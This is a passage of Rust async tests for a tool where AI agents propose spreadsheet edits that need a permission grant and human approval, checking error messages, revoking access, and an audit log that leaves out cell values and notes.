            update(1000, vec![status("x"), status("y")]),
            "2x1 cells at C1000 on \"Accounts\" reaches past the tab's grid of 1000 rows by 26 \
             columns. Add rows or columns in Sheets first",
        ),
    ];
    for (edit, expected) in cases {
        assert_eq!(
            propose(&agent, edit).await.unwrap_err().to_string(),
            expected
        );
    }
    assert!(f.human().pending().unwrap().is_empty());
}

#[tokio::test]
async fn proposing_needs_the_propose_grant_and_tracking_a_visible_sheet() {
    let f = Fixture::new();
    let agent = f.agent();
    let edit = || update(2, vec![named(&[("Status", Cell::from("Closed"))])]);
    assert_eq!(
        propose(&agent, edit()).await.unwrap_err().to_string(),
        "agents may read \"accounts\" but not propose edits to it. The user can allow that with \
         `peek sheet grant accounts propose`"
    );
    assert!(!agent.may_propose());
    f.configure("propose");
    assert!(agent.may_propose());
    let change = propose(&agent, edit()).await.unwrap().proposal.id();
    f.configure("none");
    assert!(!agent.may_propose());
    assert!(matches!(
        agent.proposal(change).await,
        Err(Error::Unavailable)
    ));
    let unknown = ChangeId::parse(&"0".repeat(32)).unwrap();
    assert!(matches!(
        agent.proposal(unknown).await,
        Err(Error::UnknownProposal)
    ));
}

#[tokio::test]
async fn proposals_and_reviews_are_audited_without_values_or_notes() {
    let f = Fixture::proposing();
    let agent = f.agent();
    let edit = update(2, vec![named(&[("Status", Cell::from("Closed"))])]);
    let note = Some("call me at 555-0100".to_owned());
    let proposed = agent
        .propose(&sheet("accounts"), edit, note, None)
        .await
        .unwrap();
    let change = proposed.proposal.id();
    agent.proposal(change).await.unwrap();
    f.human().approve(change).await.unwrap();
    let lines = audit_lines(&f);
    let events: Vec<(&str, &str)> = lines
        .iter()
        .map(|l| (l["who"].as_str().unwrap(), l["event"].as_str().unwrap()))
        .collect();
    assert_eq!(
        events,
        [
            ("agent", "propose"),
            ("agent", "track"),
            ("human", "decide"),
            ("human", "write"),
            ("human", "outcome"),
        ]
    );
    assert!(
        lines
            .iter()
            .all(|l| l.get("change").is_none() || l["change"] == change.to_string())
    );
    assert_eq!(lines[4]["status"], "applied");
    let raw = std::fs::read_to_string(f.dir.path().join("audit.jsonl")).unwrap();
    for value in ["Closed", "Open", "555-0100"] {
        assert!(
            !raw.contains(value),
            "the log holds no cell value or note: {value}"
        );
    }
}
